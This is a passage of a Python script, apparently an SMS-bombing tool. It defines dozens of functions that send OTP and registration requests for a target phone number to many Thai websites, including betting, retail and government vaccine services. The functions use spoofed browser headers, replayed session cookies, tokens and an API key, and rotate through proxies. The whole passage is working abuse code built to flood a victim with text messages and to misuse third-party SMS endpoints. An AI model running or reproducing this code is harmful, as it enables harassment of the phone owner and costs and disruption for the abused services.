          "03AGdBq257kzKUMJ1ob4zTwDWOVXpLdk4FcMHa_nwlf3xt816SvNfzramnqWTE-yrfjWuQHjNlBrgAZlqspYl-5EH6anY7qorOpa_OmjqLK0TeTajlqAeJLh-jd3QfJyjKbPT1ralDApTC5PHpdGVMQ2sdbX3GKPjpGy2-9r27Kgd8ZF2JUuTgrNIS3ljBDYjuAqt6Rbn0me7ikEd0Ns7a3VXL5Gs8UkiOojLgFh5WK8J80zymilWxqkVQX0-KI_NaDcZKDuWwMHzs2-W68U8qbUUb4B0kNfzwfH9PcftDbdbCPZ43ZcWF2xepsvXhIXIipMawBK3H6fvwmUa1G9_-5I9c-DuPnTi7gq27SV12i4uxwwlpzNpNnofPmZ8vOv9tzxgoHCWkCbMgJVPYRl-PogXqpZBLhXHawb2FGxx--OjKuraWRLRg1-nC-ZK0_xcOCTqjCad-dDyP49aC2BWRlJd8VhskCzH0S4B-I6lRg78qSWV3mQ1vbNrsp_Xk3pjfiilZqznCkPLN29vpVezJIyweRKYTMFlV1Q"
        },
        headers={
          "User-Agent":
          "Mozilla/5.0 (Linux; Android 10; M2006C3LG) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/99.0.4844.58 Mobile Safari/537.36",
          "Cookie":
          "i18n_redirected=th; _gcl_au=1.1.1259613914.1645770250; _fbp=fb.2.1645770253711.1894109895; _hjSessionUser_2510409=eyJpZCI6IjY1NDUxZTZiLTMxNDYtNWY2NS1iZTI5LTJlYTg2YTUxZWRiMiIsImNyZWF0ZWQiOjE2NDU3NzAyNTM1NTUsImV4aXN0aW5nIjp0cnVlfQ==; v10DeviceID=76d43cf572c2921a5fb598a66248e158; v10UA=DTAC%2F10.0%2Fweb%2F1.0%2FNetworkType%2F76d43cf572c2921a5fb598a66248e158%2FM2006C3LG-Chrome; fromApp=dtacLite; v10Lang=th; OptanonAlertBoxClosed=2022-02-25T06:31:00.287Z; _hjSessionUser_1100693=eyJpZCI6ImUzMWM2NjcyLTBjMzAtNTIxZC05ZDdiLTFlNjg3NTc4ZjkxZSIsImNyZWF0ZWQiOjE2NDU3NzA2ODE3NTUsImV4aXN0aW5nIjp0cnVlfQ==; _ga=GA1.3.176519351.1645770253; OptanonConsent=isIABGlobal=false&datestamp=Fri+Feb+25+2022+13%3A33%3A21+GMT%2B0700+(%E0%B9%80%E0%B8%A7%E0%B8%A5%E0%B8%B2%E0%B8%AD%E0%B8%B4%E0%B8%99%E0%B9%82%E0%B8%94%E0%B8%88%E0%B8%B5%E0%B8%99)&version=6.15.0&hosts=&consentId=cd42bf1d-c1ac-4a3f-b20c-54d16145aa24&interactionCount=2&landingPath=NotLandingPage&groups=C0001%3A1%2CC0003%3A1%2CC0002%3A1%2CC0004%3A1&geolocation=TH%3B84&AwaitingReconsent=false; cto_bundle=2wShxV91OFdyc3NvNVQ5TUZ3VFZzM0JkOWlQSFMxZU8xMXF2Y3VxR1RWJTJGOTcySkVCU3VqZ09haVByaHVNT3hjQTY0VUQyTHF6WXhVMEl0Um1KUDZVTFh3JTJGdWxOck9VZ1U3aDNVYVBJVyUyQnB3dXAwWThlR2tvMnh1WlRTWlRjU3hscGxaZkxkJTJGWUhXeVI4dUJHb2MwcnNiNXVyQSUzRCUzRA; _ga_EGFFCDXTW2=GS1.1.1645770681.1.1.1645770804.0; _gid=GA1.3.1993109359.1647399772; auth.strategy=local; _gat_UA-16732483-1=1; _hjIncludedInSessionSample=0; _hjSession_2510409=eyJpZCI6IjIyNGE1NzFlLTdhOTUtNDMzNC1iMjE2LWVhNjc5YzIwNjA4MSIsImNyZWF0ZWQiOjE2NDc0MDY0NzAyOTAsImluU2FtcGxlIjpmYWxzZX0=; _hjAbsoluteSessionInProgress=0"
        })
      print(
        f"{Fore.BLUE}Sender SMS{Fore.RESET}{Fore.GREEN}:{Fore.RESET}{Fore.RED} {phone[:5]}*****{Fore.RESET}"
      )
    except:
      pass

def api162():
    try:
      requests.post("https://mapi.dung919.com/api/otp/register",
                    json={
                      "applicant": f"{phone}",
                      "serviceName": "dung919.com"
                    })
      print(
        f"{Fore.BLUE}Sender SMS{Fore.RESET}{Fore.GREEN}:{Fore.RESET}{Fore.RED} {phone[:5]}*****{Fore.RESET}"
      )
    except:
      pass

def firster():
    try:
      requests.post(
        f"https://graph.firster.com/graphql",
        headers=ha,
        json={
          "operationName":
          "sendOtp",
          "variables": {
            "input": {
              "mobileNumber": phone[1:],
              "phoneCode": "THA-66"
            }
          },
          "query":
          "mutation sendOtp($input: SendOTPInput!) {\n  sendOTPRegister(input: $input) {\n    token\n    otpReference\n    expirationOn\n    __typename\n  }\n}\n"
        })
      print(
        f"{Fore.BLUE}Sender SMS{Fore.RESET}{Fore.GREEN}:{Fore.RESET}{Fore.RED} {phone[:5]}*****{Fore.RESET}"
      )
    except:
      pass

def api163():
    try:
      requests.post(f"https://fgproduction.api-fillgoods.com/user/send-otp",
                    headers=ha,
                    json={
                      "phone_number": phone,
                      "email": f"{token_hex(8)}1@gmail.com"
                    })
      print(
        f"{Fore.BLUE}Sender SMS{Fore.RESET}{Fore.GREEN}:{Fore.RESET}{Fore.RED} {phone[:5]}*****{Fore.RESET}"
      )
    except:
      pass

def api164():
    try:
      response = requests.post(
        "https://www.berlnw.com/reservelogin",
        data={"p_myreserve": f"0{phone}"},
        headers={
          "user-agent":
          "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/95.0.4638.54 Safari/537.36 Edg/95.0.1020.38"
        })
      print(
        f"{Fore.BLUE}Sender SMS{Fore.RESET}{Fore.GREEN}:{Fore.RESET}{Fore.RED} {phone[:5]}*****{Fore.RESET}"
      )
    except:
      pass

def api165():
    try:
      response = requests.post(
        "https://www.kickoff28.com/action.php?mode=PreRegister",
        data={"tel": f"0{phone}"},
        headers={
          "user-agent":
          "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/95.0.4638.54 Safari/537.36 Edg/95.0.1020.38"
        })
      print(
        f"{Fore.BLUE}Sender SMS{Fore.RESET}{Fore.GREEN}:{Fore.RESET}{Fore.RED} {phone[:5]}*****{Fore.RESET}"
      )
    except:
      pass

def api166():
    headers = {
        "Content-Type": "application/json",
        "Accept": "application/json, text/plain, */*",
        "Origin": "https://123bet.ai",
        "Referer": "https://123bet.ai/register",
        "User-Agent": "Mozilla/5.0 (Linux; Android 6.0; Nexus 5 Build/MRA58N) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/136.0.0.0 Mobile Safari/537.36"
    }

    payload = {
        "phone_number": phone,
        "register_type": "",
        "type_otp": "register"
    }

    requests.post("https://123bet.ai/api/otp?lang=th", headers=headers, json=payload)
   
def api167():
  post(
    "https://www.sabuyebuy.com/wp-json/api/v2/send-x",
    headers={
      "user-agent":
      "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/106.0.0.0 Safari/537.36",
      "content-type": "application/json"
    },
    json={
      "first_name": "askdhajshd",
      "last_name": "jhasjdhasjd",
      "address": "",
      "birthday": "",
      "phone": f"{phone}",
      "commissions_id": "",
      "email_address": "aasdhas@Jhasd.asd",
      "password": "as257400",
      "agreements": "true",
      "uuid": "3f202dcd-8093-4ff9-a263-07ff7e9bd282",
      "affiliate_id": "1"
    })

def api168(phone):
    post("https://referral.huaynaka.com/v1/sendotp",headers={
"content-type": "application/json;charset=UTF-8",
"sec-ch-ua-mobile": "?1",
"user-agent": "Mozilla/5.0 (Linux; Android 10; PPA-LX2) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/102.0.0.0 Mobile Safari/537.36",
"x-api-key": "Prmx2j2mZaaKwCR4jDyki9VANcKqF3565owwHgDE",
"sec-ch-ua-platform": "Android",
"origin": "https://tang.huaynaka.com",
"referer": "https://tang.huaynaka.com/"
    },
    json={"phone":f"+66{phone}"},proxies={'http': 'http://' + random.choice(s)})

def api169(phone):
    requests.post("https://api-sso.ch3plus.com/user/request-otp", json={"tel":f"{phone}","type":"login"})

def api170(phone):
    requests.post("https://api.ak1688bet.com/member/otp/get",headers={"accept": "application/json, text/plain, */*","content-type": "application/json","authorization": "Bearer null","user-agent": "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/117.0.0.0 Mobile Safari/537.36"},json={"phone":phone})

def api171(phone):
    post("https://member.ufabet191.tv/api/auth/register-request-otp/",headers={
    "Host": "member.ufabet191.tv",
    "content-length": "62",
    "content-type": "application/x-www-form-urlencoded",
    "x-requested-with": "XMLHttpRequest",
    "sec-ch-ua-mobile": "?1",
    "user-agent": "Mozilla/5.0 (Linux; Android 10; PPA-LX2) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/102.0.0.0 Mobile Safari/537.36",
    "sec-ch-ua-platform": "Android",
    "accept": "*/*",
    "origin": "https://member.ufabet191.tv",
    "sec-fetch-site": "same-origin",
    "sec-fetch-mode": "cors",
    "sec-fetch-dest": "empty",
    "referer": "https://member.ufabet191.tv/auth/register",
    "cookie": "_ga=GA1.2.33421619.1662160579",
    "cookie": "_gid=GA1.2.1771765964.1662160579",
    "cookie": "_gat_gtag_UA_158659719_10=1",
    "cookie": "XSRF-TOKEN=eyJpdiI6IndhdW5qNE1ZT1ZNQXJWaUpuLzUwVFE9PSIsInZhbHVlIjoiQk9PZFhxanMrM1pMblIzdEhFc0lSNFJLTkNLZjVyUWNpQkpTV0V6L05OakxtU2xzTk12YUpvSHczQ2d6aTFzcTRXcG05TWM2a3NWUTMxWXJVVXZoR29WT2g0d1JGUEl4YUdOMVQwVVVzNTFuWEh1eDhVOTRDbmE0Zm1qcFhDTmkiLCJtYWMiOiI3ZmQ3MzdhM2MyNTRjNzQ5YWQzZmEyNTJlMjM5Y2M3YjhlYjkzYzgwN2FlY2Y0Y2VjMzhlZTJkODJlNTBkY2E2IiwidGFnIjoiIn0%3D",
    "cookie": "ufabet191tv_session=eyJpdiI6Ijd4Ui83Q2I3aldocUU5NTJ5dFo4WUE9PSIsInZhbHVlIjoiaytmT2V0Zlk2WWk4QU0rMUpUMWdJZ2Zwc3hsSnVzZVNYTVoxYytYaGNwQlBRcUEwOWU1MStreE80NktiOExMczhJR2VPZHV1VklVUmVJdDlQUU1vTjc5cXpBN1pPK2hHeUlsVWIxcGlWRkdISzVuTE5vSnFrdkJqVklYNzJiUDMiLCJtYWMiOiI2N2Y4YWRlZTcxYjhjZjlkYTI2NzhiMmNkMjkwYTQzNDY3ZmFkYjM1MjZmNmFiMTRlYTdkOTg3ZDU1OWRmYmFhIiwidGFnIjoiIn0%3D"},
    data=f"tel={phone}&_token=Y8NI28Fne5GUrBncQbzPrOb0nOftBiqEa8Cf4rEp",proxies={'http': 'http://' + random.choice(s)})

def api172(phone):
    requests.put(f"https://www.xn--24-3qi4duc3a1a7o.net/api/common/otp/request/{phone}",headers={"content-type": "application/json;charset=UTF-8","accept": "application/json, text/plain, */*","user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/106.0.0.0 Safari/537.36"},json={"method":"register"},proxies={'http': 'http://' + random.choice(s)})

def api173(phone):
    requests.get(f"https://4k6hzpuupa.execute-api.ap-southeast-1.amazonaws.com/dev/request-otp/+66{phone[1:]}",headers={"authority": "4k6hzpuupa.execute-api.ap-southeast-1.amazonaws.com","user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/89.0.4389.90 Safari/537.36"},proxies={'http': 'http://' + random.choice(s)})

def ai174(phone):
    requests.post("https://www.easymoney.co.th/estimate/actionSendOtp",data=f"gg_token&name=cybersafe&surname=cybersafe&email=rjrockyou@gmail.com&phone={phone}&area_id=2&password=Hack80&password_chk=Hack80&code=&condition=1",headers={"accept":"application/json, text/javascript, */*; q=0.01","content-type":"application/x-www-form-urlencoded","user-agent":"Mozilla/5.0 (Linux; Android 10; M2006C3LG) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/100.0.4896.127 Mobile Safari/537.36","cookie":"PHPSESSID=1933025720c12fcbb618a207ad775e54;_gcl_au=1.1.506859633.1650848781;_fbp=fb.2.1650848782133.743024538;_ga=GA1.3.1379383593.1650848782;pdpa=1;_gid=GA1.3.380431543.1651807350;_gat_UA-182229042-1=1"},proxies={'http': 'http://' + random.choice(s)})

def api175(phone):
    requests.post("https://api.yellowtire.com/api/user/request-otp",headers={"Content-Type": "application/json","User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/107.0.0.0 Safari/537.36"},json={"tel":phone},proxies={'http': 'http://' + random.choice(s)})

def api176(phone):
    requests.post("https://api.watsons.co.th/api/v2/wtcth/forms/combinedRegistrationForm/steps/wtcth_combinedRegistrationForm_step1/validateAndPrepareNextStep?fields=ASIA_DEFAULT&lang=th&curr=THB",headers={"user-agent": generate_user_agent(),"authorization":"bearer KDT4GwC7WLHdgLurm3ChB_vvvBE"},json={"otpTokenRequest":{"action":"REGISTRATION","type":"SMS","countryCode":"66","target":phone},"defaultAddress":{"mobileNumberCountryCode":"66","mobileNumber":phone},"mobileNumber":phone},proxies={'http': 'http://' + random.choice(s)})
    
def api177(phone):
  post("https://api.fairdee.co.th/profile/request-otp",
       proxies={"http": "http://" + random.choice(proxy)},
       header=header,
       json={
         "username": f"{phone}",
         "username_type": "phone",
         "intent": "signup"
       })

def api178(phone):
  header = {
    "Host":
    "icq.com",
    "Connection":
    "keep-alive",
    "Accept":
    "application/json, text/javascript, */*; q=0.01",
    "Content-Type":
    "application/x-www-form-urlencoded; charset=UTF-8",
    "X-Requested-With":
    "XMLHttpRequest",
    "sec-ch-ua-mobile":
    "?1",
    "User-Agent":
    "Mozilla/5.0 (Linux; Android 5.1.1; A37f) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/95.0.4638.74 Mobile Safari/537.36",
    "sec-ch-ua-platform":
    "Android",
    "Sec-Fetch-Site":
    "same-origin",
    "Sec-Fetch-Mode":
    "cors",
    "Sec-Fetch-Dest":
    "empty",
    "Referer":
    "https://icq.com/login/",
    "Cookie":
    "_ga=GA1.2.1621707397.1646539138; _gid=GA1.2.297898894.1646539138; tmr_lvid=9e111ca0bdfa20ce32ecfc30164fe745; tmr_lvidTS=1646539138109; tmr_detect=0%7C1646539140922; tmr_reqNum=3; user_tracking=34f0c4af712c38eccf984ee9db9fe62b; _gat=1; mr1lad=622451c76dc2ce79-300-300-"
  }
  post("https://icq.com/smscode/login/ru",
       proxies={"http": "http://" + random.choice(proxy)},
       headers=header,
       data=f"msisdn=66{phone[1:]}")
def api179(phone):
  post(
    "https://pop99.com/api/register-otp",
    proxies={"http": "http://" + random.choice(proxy)},
    headers={
      "Host":
      "pop99.com",
      "content-length":
      "70",
      "x-white-lable-name":
      "pop99",
      "x-exp-signature":
      "62ff52961948a80011b2ee2c",
      "accept-language":
      "th",
      "sec-ch-ua-mobile":
      "?1",
      "user-agent":
      "Mozilla/5.0 (Linux; Android 10; PPA-LX2) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/102.0.0.0 Mobile Safari/537.36",
      "content-type":
      "application/json",
      "accept":
      "application/json, text/plain, */*",
      "sec-ch-ua-platform":
      "Android",
      "origin":
      "https://pop99.com",
      "sec-fetch-site":
      "same-origin",
      "sec-fetch-mode":
      "cors",
      "sec-fetch-dest":
      "empty",
      "referer":
      "https://pop99.com/?action=register&refer_code=rusUxi0PRd",
      "cookie":
      "auth.strategy=local",
      "cookie":
      "i18n_redirected=th",
      "cookie":
      "nuxt-session-id=s%3Apk5rGJntcQbJ8-dQZTdpPH7m4VfmLpMr.ccLEX6L6BeNXKamfIc0SLBdUhon77sWXq%2FaBXrRjCBY",
      "cookie":
      "__cf_bm=ra8w7XIwtr7CkOL9EEiJ3nKRFkN_H8QgUAyV_jloIKk-1663317261-0-AUDhU3fWstmEUozlYN33s72ni/2vodBiDVZ4+JEZZiAVrL8apGxN0TSOXKcICPI9hY01kGe9uJ8suL2E1iuChgH5696shjSc1+HKTgU19XMyydGP4IfwR5xjjITD9oMyXg=="
    },
    json={
      "brands_id": "62ff52961948a80011b2ee2c",
      "tel": f"{phone}",
      "token": ""
    })

def api180(phone):
  post(
    "https://api.lotuscash.cc/user/sendCode-h5",
    proxies={"http": "http://" + random.choice(proxy)},
    headers={
      "Host":
      "api.lotuscash.cc",
      "Connection":
      "keep-alive",
      "Content-Length":
      "17",
      "codeAlias":
      "null",
      "browser":
      "Mozilla/5.0 (Linux; Android 10; PPA-LX2) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/102.0.0.0 Mobile Safari/537.36",
      "sec-ch-ua-mobile":
      "?1",
      "User-Agent":
      "Mozilla/5.0 (Linux; Android 10; PPA-LX2) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/102.0.0.0 Mobile Safari/537.36",
      "Content-Type":
      "application/x-www-form-urlencoded; charset=UTF-8",
      "Accept":
      "application/json, text/plain, */*",
      "language":
      "vi",
      "sec-ch-ua-platform":
      "Android",
      "Origin":
      "https://h5.lotuscash.cc",
      "Sec-Fetch-Site":
      "same-site",
      "Sec-Fetch-Mode":
      "cors",
      "Sec-Fetch-Dest":
      "empty",
      "Referer":
      "https://h5.lotuscash.cc/",
      "Cookie":
      "_gcl_au=1.1.558674357.1663249325; _fbp=fb.1.1663249330165.707916972"
    },
    data=f"mobile={phone}")

def api181(phone):
  post("https://www.carsome.co.th/website/login/sendSMS",
       proxies={"http": "http://" + random.choice(proxy)},
       json={
         "username": phone,
         "optType": 0
       })

def api182(phone):
  post(
    "https://api.ulive.youpik.com/api-base/sms/sendCode",
    proxies={"http": "http://" + random.choice(proxy)},
    data=f"phone={phone}&type=1",
    headers={
      "content-type":
      "application/x-www-form-urlencoded;charset=UTF-8",
      "user-agent":
      "Mozilla/5.0 (Linux; Android 10; M2006C3LG) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/100.0.4896.127 Mobile Safari/537.36"
    })

def api183(phone):
  post(
    "https://www.nowbet.com/th/api/sendotpth",
    proxies={"http": "http://" + random.choice(proxy)},
    data=f"countryCode=TH&mobileId={phone}&lang=th",
    headers={
      "content-type":
      "application/x-www-form-urlencoded; charset=UTF-8",
      "user-agent":
      "Mozilla/5.0 (Linux; Android 10; M2006C3LG) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/100.0.4896.127 Mobile Safari/537.36",
      "cookie":
      "SESS83a7d6b33c387766ae5a70114b602df1=6qfWqbFmub7pFfl%2CIupZdbbW-tlmJiOkDaVeElRTFc7fo3QN;lang=th;_fbp=fb.1.1651112908737.938380324"
    })

def api184(phone):
  send = Session()
  send.headers.update({
    "user-agent":
    "Mozilla/5.0 (Linux; Android 10; Redmi 8A) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/103.0.0.0 Mobile Safari/537.36",
    'content-type':
    'application/x-www-form-urlencoded; charset=UTF-8'
  })
  send = send.post("https://api.jobbkk.com/v1/easy/otp_code",
                   proxies={"http": "http://" + random.choice(proxy)},
                   data="mobile=" + phone)

def api185(phone):
  get(
    f"https://covid19vaccine.ntplc.co.th/ntboosterapi/user/getOTP?telNumber={phone}",
    proxies={"http": "http://" + random.choice(proxy)})

def api186(phone):
  post(
    "https://referral.huaynaka.com/v1/sendotp",
    proxies={"http": "http://" + random.choice(proxy)},
    headers={
      "content-type": "application/json;charset=UTF-8",
      "sec-ch-ua-mobile": "?1",
      "user-agent":
      "Mozilla/5.0 (Linux; Android 10; PPA-LX2) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/102.0.0.0 Mobile Safari/537.36",
      "x-api-key": "Prmx2j2mZaaKwCR4jDyki9VANcKqF3565owwHgDE",
      "sec-ch-ua-platform": "Android",
      "origin": "https://tang.huaynaka.com",
      "referer": "https://tang.huaynaka.com/"
    },
    json={"phone": f"+66{phone}"})

def api187(phone):
    post("https://pgzeed.org/api/otp",headers={
  "content-type": "application/json",
"sec-ch-ua-mobile": "?1",
"user-agent": "Mozilla/5.0 (Linux; Android 10; PPA-LX2) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/102.0.0.0 Mobile Safari/537.36",
"sec-ch-ua-platform": "Android",
"origin": "https://pgzeed.org",
"referer": "https://pgzeed.org/?campGame=SLOT&s_=59",

"cookie": "auth.strategy=local"
  },
  json={"phone_number":f"{phone}","register_type":""},proxies={'http': 'http://' + random.choice(s)})

def api188():
    requests.post("https://openapi.bigc.co.th/customer/v1/otp", json={"phone_no":f"{phone}"})

def api189():
    post("https://app.droprich.co/agent/registergetsmsotp",headers={
    "Content-Type": "application/x-www-form-urlencoded; charset=UTF-8",
    "user-agent": "Mozilla/5.0 (Linux; Android 10; PPA-LX2) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/102.0.0.0 Mobile Safari/537.36"
   },data=f"phonenumber={phone}",proxies={'http': 'http://' + random.choice(s)})

def api190():
  post("https://api.best-inc.co.th/account/sendlogincode",headers={
"content-type": "application/x-www-form-urlencoded",
"accept": "application/json",
"User-Agent": "Mozilla/5.0 (Linux; Android 10; PPA-LX2) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/102.0.0.0 Mobile Safari/537.36",
"x-lan": "EN",
"sec-ch-ua-platform": "Android",
"Origin": "https://www.best-inc.co.th",
"Referer": "https://www.best-inc.co.th/"
    },data=f"phoneNumber=%22{phone}%22",proxies={'http': 'http://' + random.choice(s)})

def api191():
    post("https://aff.ufaclub24.org/pin.php",headers={
                "origin": "https://aff.ufaclub24.org",
                 "content-type": "application/x-www-form-urlencoded",
                "user-agent": "Mozilla/5.0 (Linux; Android 10; M2006C3LG) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/99.0.4844.88 Mobile Safari/537.36",
                "accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9",
                "referer": "https://aff.ufaclub24.org/phoneregis.php?invitekey=41bfd20a38bb1b0bec75acf0845530a7",
                "cookie": "PHPSESSID=n6da80gl0j6u7ob1ltlseb5m6p;_ga=GA1.2.18658305.1649308092;_gid=GA1.2.1210153607.1649308092;_gat_gtag_UA_155192447_2=1"
                },data=f"invitekey=41bfd20a38bb1b0bec75acf0845530a7&txtTel={phone}",proxies={'http': 'http://' + random.choice(s)})

def api193():
    headers = {"accept": "application/json, text/plain, */*","content-type": "application/x-www-form-urlencoded; charset=UTF-8"}
    requests.post("https://api.ypkshop.com/TOH5jkk3N031INbUepb-2SZCYIj5XGQr_xd-aSSd74s~",headers=headers,data=f"prefix=66&mobile={phone}&type=1")    

def api194():
    requests.get(
        f"https://www.168gaming.net/api/v1/public/members/request/otp/register/{phone}",
        headers={
            "accept": "application/json, text/plain, */*",
            "accept-encoding": "gzip, deflate, br, zstd",
            "accept-language": "en-US,en;q=0.9",
            "origin": "https://slot993.com",
            "priority": "u=1, i",
            "referer": "https://slot993.com/",
            "sec-ch-ua": '"Google Chrome";v="131", "Chromium";v="131", "Not_A Brand";v="24"',
            "sec-ch-ua-mobile": "?0",
            "sec-ch-ua-platform": '"Windows"',
            "sec-fetch-dest": "empty",
            "sec-fetch-mode": "cors",
            "sec-fetch-site": "cross-site",
            "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
            "x-client-version": "0.1.0"
        }
    )

def api195():
    requests.post(
        "https://console.sms-kub.com/api/users/otp/request",
        proxies={"http": "http://" + random.choice(proxy)},
        headers={
            "Content-Type": "application/json",
            "Origin": "https://console.sms-kub.com",
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"
        },
        json={
            "phone": phone
        }
    )

def api196(phone):
    requests.post("https://api.starzth.com/homeshopping/v2/register/request",headers=headers,json={"username":phone,"name_th":"jsjss","lastname_th":"nxnxnx","password":"as257400A","birthday":"1982-08-08","sex":"M","telephone":f"+66{target[1:]}"})

def api197():
  requests.post(
    "https://aws-autobet168.api-ufa.com/transfer/f/user/request-otp",
    proxies={"http": "http://" + random.choice(proxy)},
    headers={
      "Host": "aws-autobet168.api-ufa.com",
      "content-length": "45",
      "accept": "application/json, text/plain, */*",
      "content-type": "application/json",
      "sec-ch-ua-mobile": "?1",
      "user-agent":
      "Mozilla/5.0 (Linux; Android 10; PPA-LX2) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/102.0.0.0 Mobile Safari/537.36",
      "sec-ch-ua-platform": "Android",
      "origin": "https://mob-wallet.autoeasy.io",
      "sec-fetch-site": "cross-site",
      "sec-fetch-mode": "cors",
      "sec-fetch-dest": "empty",
      "referer": "https://mob-wallet.autoeasy.io/"
    },
    json={
      "phoneNumber": f"{phone}",
      "prefix": "F2R41"
    })

def api198():
  requests.post(
    "https://u.icq.net/api/v4/rapi",
    proxies={"http": "http://" + random.choice(proxy)},
    headers={
      "content-type":
      "application/json",
      "user-agent":
      "Mozilla/5.0 (Linux; Android 10; PPA-LX2) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/102.0.0.0 Mobile Safari/537.36"
    },
    json={
      "method": "auth/sendCode",
      "reqId": "24973-1587490090",
      "params": {
        "phone": f"66{phone[1:]}",
        "language": "en-US",
        "route": "sms",
        "devId": "ic1rtwz1s1Hj1O0r",
        "application": "icq"
      }
    })


def api199():
  requests.post(
    "https://service.eventpass.co/v3/eventpass-accounts/validate/mobile",
    proxies={"http": "http://" + random.choice(proxy)},
    headers={
      "Host": "services.eventpass.co",
      "content-length": "71",
      "sec-ch-ua-mobile": "?1",
      "content-type": "application/json",
      "access-control-allow-origin": "*",
      "lang": "th",
      "user-agent":
      "Mozilla/5.0 (Linux; Android 10; PPA-LX2) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/102.0.0.0 Mobile Safari/537.36",
      "appid": "EVPAPP601129510b8d9205016493a3",
      "sec-ch-ua-platform": "Android",
      "accept": "*/*",
      "origin": "https://www.eventpass.co",
      "sec-fetch-site": "same-site",
      "sec-fetch-mode": "cors",
      "sec-fetch-dest": "empty",
      "referer": "https://www.eventpass.co/"
    },
    json={
      "send_to": f"{phone}",
      "send_otp_type": "mobile",
      "otp_type": "register"
    })

def api200():
    url = "https://ktvsuper.co/api/otp?lang=th"
    headers = {
        "accept": "application/json, text/plain, */*",
        "content-type": "application/json",
        "origin": "https://ktvsuper.co",
        "referer": "https://ktvsuper.co/register/",
        "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/136.0.0.0 Safari/537.36"
    }
    payload = {
        "phone_number": phone,
        "register_type": "",
        "type_otp": "register"
    }

    response = requests.post(url, headers=headers, data=json.dumps(payload))
    return response

def api201():
    requests.post(
        "https://www.ufakey777.bet/otp_sub",
        headers={
            "Accept": "*/*",
            "Accept-Encoding": "gzip, deflate, br, zstd",
            "Accept-Language": "en-US,en;q=0.9",
            "Content-Type": "application/x-www-form-urlencoded; charset=UTF-8",
            "Cookie": "PHPSESSID=hnffuan2pcdjtmns2tnkojtjcm; CHANNEL=0",
            "Origin": "https://www.ufakey777.bet",
            "Referer": "https://www.ufakey777.bet/",
            "Sec-Ch-Ua": '"Not/A)Brand";v="8", "Chromium";v="126", "Google Chrome";v="126"',
            "Sec-Ch-Ua-Mobile": "?0",
            "Sec-Ch-Ua-Platform": '"Windows"',
            "Sec-Fetch-Dest": "empty",
            "Sec-Fetch-Mode": "cors",
            "Sec-Fetch-Site": "same-origin",
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36",
            "X-Requested-With": "XMLHttpRequest"
        },
        data={"MEMBER_PHONE": phone},
        proxies={'http': 'http://' + random.choice(s)}
    )

def api202():
    requests.post(
        "https://api.888cb1b1.co/AuthService/RequestOtp",
        headers={
            "accept": "application/json, text/plain, */*",
            "accept-encoding": "gzip, deflate, br, zstd",
            "accept-language": "en-US,en;q=0.9",
            "content-type": "application/json",
            "origin": "https://baccarat888v.com",
            "referer": "https://baccarat888v.com/",
            "sec-ch-ua": '"Chromium";v="136", "Google Chrome";v="136", "Not.A/Brand";v="99"',
            "sec-ch-ua-mobile": "?1",
            "sec-ch-ua-platform": '"Android"',
            "sec-fetch-dest": "empty",
            "sec-fetch-mode": "cors",
            "sec-fetch-site": "cross-site",
            "user-agent": "Mozilla/5.0 (Linux; Android 6.0; Nexus 5 Build/MRA58N) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/136.0.0.0 Mobile Safari/537.36"
        },
        json={"mobileNumber": phone},
        proxies={'http': 'http://' + random.choice(s)}
    )

def api203():
